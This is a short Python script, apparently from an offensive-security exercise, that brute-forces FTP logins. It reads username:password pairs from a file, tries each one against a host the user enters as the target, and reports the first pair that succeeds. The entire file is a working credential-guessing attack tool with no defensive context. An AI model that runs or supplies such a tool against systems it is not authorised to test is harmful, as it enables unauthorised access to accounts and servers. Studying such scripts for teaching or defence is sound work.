#!/usr/bin/python

import ftplib

def bruteLogin(hostname, passwdFile):
    try:
        file = open(passwdFile, 'r')
    except:
        print('[!!] File doesnt exist')

    for line in file.readlines():
        userName = line.split(':')[0]
        passWord = line.split(':')[1].strip('\n')
        print('[+] Trying: ' + userName + '/' + passWord)
        try:
            ftp = ftplib.FTP(hostname)
            login = ftp.login(userName, passWord)
            print('[+] ' + str(hostname) + ' FTP Login Succeeded: ' + userName + '/' + passWord)
            ftp.quit()
            return (userName, passWord)
        except:
            pass
    print("[-] Password not in the list")

host = input('[*] Enter Host IP to target: ')
passwdFile = input('[*] Enter user/password file path: ')
bruteLogin(host, passwdFile)